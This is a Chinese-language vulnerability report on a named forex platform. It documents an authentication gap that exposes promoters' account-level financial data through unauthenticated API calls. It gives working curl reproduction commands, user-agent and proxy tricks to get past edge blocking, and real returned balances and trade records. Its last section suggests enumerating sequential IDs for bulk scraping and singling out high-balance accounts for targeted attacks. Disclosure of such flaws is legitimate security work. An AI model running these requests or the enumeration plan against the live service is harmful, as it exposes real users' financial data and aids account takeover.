# open.wetradefx-cn.com /social/front/* 未认证读取任意推广人账户级金融数据

## 0. 结论
同一处 Spring Security 认证链白名单缺口，暴露的是**一整族只读接口**，不止单条 orderRecord：
- `/social/front/follower/provide/{finance,trade,equity,performance/days}`
- `/social/front/provider/{orderRecord, orderRecord/stat, getProvideRiskIndicators, getProvideLotStatistics}`

匿名仅凭 `provideId` 即可读取某推广人的**账户余额、净值曲线、出入金、逐日盈亏、逐笔成交、胜负统计、风险指标**。
API 返回值与平台官方前端详情页显示值**逐项一致**（二级真值对账），故为真实生产数据，不是演示/公开常量。

## 1. 前置条件
- 直连 `https://open.wetradefx-cn.com`，**必须 `--noproxy '*'`**：走本地代理/代理池会被边缘 403 或返回代理页 → 假阴性。
- 普通桌面浏览器 UA（Chrome 130+）；**Headless UA 或 curl 默认 UA 会被边缘 403**。
- 无需 Cookie / Bearer / 签名 / 会话。
- `provideId` 为小整数（2 万～3 万量级），可由同域匿名榜单直接取得，无需枚举。

## 2. 端点清单（2026-11-10 匿名实测，均 200）

| 方法 | 路径 | 关键参数 | 返回内容 |
|---|---|---|---|
| GET | `/social/official/legends/getLatest` | 无 | 榜单 top10，含 `provideId`、`providerName`、`profitRate` |
| GET | `/social/front/follower/provide/finance/{id}` | `provideId`、`openType=2` | `balance`、`equity`、`initialBalance`、`deposit`、`withdraw`、`profit`、`netProfit`、`currency` |
| GET | `/social/front/follower/provide/trade/{id}` | `provideId`、`openType=2` | `closeVolume`、`closeTradesLot`、`closeProfitVolume`、`closeLossVolume`、`winRate`、`avgNetProfitRate`、`avgTradeVolume`、`symbolCount[]` |
| GET | `/social/front/follower/provide/equity` | `provideId`、`openType=2` | `days[]`：逐日 `balance`/`equity`/`deposit`/`withdraw` |
| GET | `/social/front/follower/provide/performance/days` | `provideId`、`openType=2` | `days[]`：逐日 `profitForDay`/`profitRate`/`netProfitForDay`/`deposit`/`withdraw` |
| GET | `/social/front/provider/orderRecord` | `provideId`、`current`、`size` | 逐笔 `symbol`/`cmd`/`volume`/`openTime`/`openPrice`/`closeTime`/`closePrice`/`commission`/`profit`/`netProfit` |
| GET | `/social/front/provider/orderRecord/stat` | `provideId` | `totalProfit`、`totalNetProfit`、`totalVolume` |
| POST | `/social/front/provider/getProvideRiskIndicators` | JSON `{"provideId":"<id>","openType":2}` | `maxDrawdownRate`、`maxDrawdownAmount`、`profitLossRatio`、`maxFalloutPeriod`、`tradingFrequency` |
| POST | `/social/front/provider/getProvideLotStatistics` | JSON `{"provideId":"<id>","openType":2}` | `provideTradeSymbolCounts[]`：逐日 `symbolLot` |

**路径形式陷阱**：
- `finance/<id>`、`trade/<id>` 是「路径 id + query 同名参数」。
- `equity`、`performance/days` **只能 query 传参**；写成 `/equity/<id>` 或 `/performance/days/<id>` 返回 404，不要据此判定接口已下线/已修复。

## 3. 复现命令

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
B=https://open.wetradefx-cn.com
C="curl -sS -k --noproxy '*' -A $UA -H Origin:https://portal2.wetradefx-cn.com"

# 3.1 匿名取真实 provideId
$C "$B/social/official/legends/getLatest"

ID=22028
# 3.2 账户资金面（最关键：balance/equity/出入金/净利）
$C "$B/social/front/follower/provide/finance/$ID?provideId=$ID&openType=2"
# 3.3 净值曲线 + 逐日盈亏
$C "$B/social/front/follower/provide/equity?provideId=$ID&openType=2"
$C "$B/social/front/follower/provide/performance/days?provideId=$ID&openType=2"
# 3.4 成交统计 + 逐笔成交
$C "$B/social/front/follower/provide/trade/$ID?provideId=$ID&openType=2"
$C "$B/social/front/provider/orderRecord?provideId=$ID&current=1&size=10"
$C "$B/social/front/provider/orderRecord/stat?provideId=$ID"
# 3.5 风险指标 + 逐日手数
curl -sS -k --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -X POST -d "{\"provideId\":\"$ID\",\"openType\":2}" \
  "$B/social/front/provider/getProvideRiskIndicators"
curl -sS -k --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -X POST -d "{\"provideId\":\"$ID\",\"openType\":2}" \
  "$B/social/front/provider/getProvideLotStatistics"
```

### 实测返回值（provideId=22028，未脱敏的部分均为公开数值）
```json
// finance  200 315B
{"code":0,"data":{"balance":"13449.59","equity":"13449.59","initialBalance":"500.00",
 "deposit":"0.00","withdraw":"0.00","profit":"63039.69","netProfit":"62914.40","currency":"USD"}}

// trade    200 697B
{"closeVolume":36,"positionVolume":0,"closeTradesLot":"16.63","closeProfitVolume":25,
 "closeLossVolume":11,"winRate":"0.69","avgNetProfitRate":"2999.02","avgNetLossRate":"-1096.48","avgTradeVolume":"0.46"}

// orderRecord 200 3146B
{"records":[{"symbol":"XAUUSD.pro","volume":"0.01","openPrice":"4523.76","closePrice":"4527.89",
 "commission":"-0.07","profit":"4.13","netProfit":"4.06"}, ...],"total":36}

// stat     200 125B
{"totalProfit":"63039.69","totalNetProfit":"63039.69","totalVolume":"16.63"}

// riskIndicators 200 181B
{"maxDrawdownRate":"60.60","maxDrawdownAmount":"9471.48","profitLossRatio":"2.7:1",
 "maxFalloutPeriod":10,"tradingFrequency":"0.58"}

// getLatest 200
{"code":0,"data":{"top10":[{"provideId":22028,"providerName":"<推广人昵称>","profitRate":125.8288},
 {"provideId":27343,...}]}}
```

## 4. 二级真值对账（证明是真实账户数据）
在浏览器里渲染**官方前端**详情页（portal2 域，前端动态路由需 `generateRoutes(['admin'])` + `addRoutes` 后 push 路由），
同 provideId 的页面文本与匿名 API 返回值逐项一致：

| 页面显示 | 匿名 API 字段 |
|---|---|
| Balance 13,449.59 | `finance.balance=13449.59` |
| Equity 13,449.59 | `finance.equity=13449.59` |
| Initial Deposit 500.00 | `finance.initialBalance=500.00` |
| Total Net Profit 62,914.40 | `finance.netProfit=62914.40` |
| Total Profit 63,039.69 | `finance.profit` / `stat.totalProfit` |
| Lots 16.63 | `trade.closeTradesLot` / `stat.totalVolume` |
| Closed Trades 36 / 25 / 11 | `trade.closeVolume/closeProfitVolume/closeLossVolume` |
| Win Rate 69% | `trade.winRate=0.69` |
| Average Profit 2,999.02 / Average Loss -1,096.48 | `avgNetProfitRate` / `avgNetLossRate` |
| Max DD 60.60% · 9,471.48 · 2.7:1 · 10 day | `riskIndicators.*` |
| 逐笔 4523.76 → 4527.89 +4.13 | `orderRecord.records[0]` |

页面渲染时 `/social/front/*` 请求本身也是**原生匿名 200**（未携带会话），说明前端页面直接以同一匿名接口取数。

## 5. 对照与负控（必做）
```bash
# a) 不存在的 id → 空数据，证明范围由客户端自报 id 决定
$C "$B/social/front/provider/orderRecord?provideId=99999999&current=1&size=10"
# → {"records":[],"total":0}
$C "$B/social/front/provider/orderRecord/stat?provideId=99999999"
# → totalProfit=0.00

# b) 同族仍在认证链后的端点 → 证明是白名单缺口，而非整站无鉴权
$C -i "$B/social/front/provider/incomeDetails/v2?provideId=&promoterId=&promoterFlag=false"
# → 401 {"code":401,"message":"Full authentication is required to access this resource"}

# c) 不存在路径 → 404，排除边缘对任意路径兜底 200
$C -i "$B/social/__nonexist_probe__"
```

## 6. 判据汇总
| 现象 | 结论 |
|---|---|
| finance 200 且 `balance`/`equity` 为带小数金额 | 未认证读他人账户资金（实锤） |
| orderRecord 200 且 `total>0` 且 records 含 symbol/price/profit | 未认证读他人逐笔成交（实锤） |
| 同 id 的 trade/stat/riskIndicators 数值互相自洽 | 同一数据面无鉴权且一致 |
| equity / performance/days 200 返回逐日数组 | 未认证读他人净值曲线与逐日盈亏 |
| 页面显示值与 API 值逐项一致 | 二级真值对账成立：读到的是生产真实数据 |
| provideId=99999999 → 空/0 | 负控成立：非公开常量，范围由 id 决定 |
| incomeDetails 401、不存在路径 404 | 白名单缺口，不是整站无鉴权/边缘兜底 |

## 7. 失败时的常见原因
1. 走了本地代理或代理池 → 403 或代理页；一律 `--noproxy '*'`。
2. 用 Headless/curl 默认 UA → 边缘 403；换桌面浏览器 UA。
3. 把 `/equity/<id>`、`/performance/days/<id>` 的 404 当成「接口已修复」→ 错判，正确形式是 query 传 `provideId`。
4. provideId 抄错或该推广人无成交 → `total=0`/金额 0，是空数据不是被拦截。
5. 只测到 incomeDetails 等 401 端点就下「该域已鉴权」结论 → 漏报，必须逐端点对照。
6. 用页面上的「展示单位/四舍五入」值直接比对 → 注意页面展示 2 位小数，比对时按字符串或数值四舍五入对齐。

## 8. 影响面与后续方向
- 只读面：任一 `provideId` 即可拿到该推广人的**余额/净值/出入金/累计净利/逐日盈亏/逐笔成交/风险指标**；id 为小整数可顺序枚举，支持批量抓取全平台推广人业绩与账户资金规模。
- 本组自身无写操作；但 finance 中的 `balance`/`equity` 是账户级字段，可用于**筛选高余额账户**并配合其他面（登录/找回/支付）做定向攻击。
- 后续可查：`openType` 其他取值、`provideId` 与 `userId`/`provideLogin` 的映射是否允许跨推广人读取，以及是否存在同族 POST 写接口同样落在白名单外。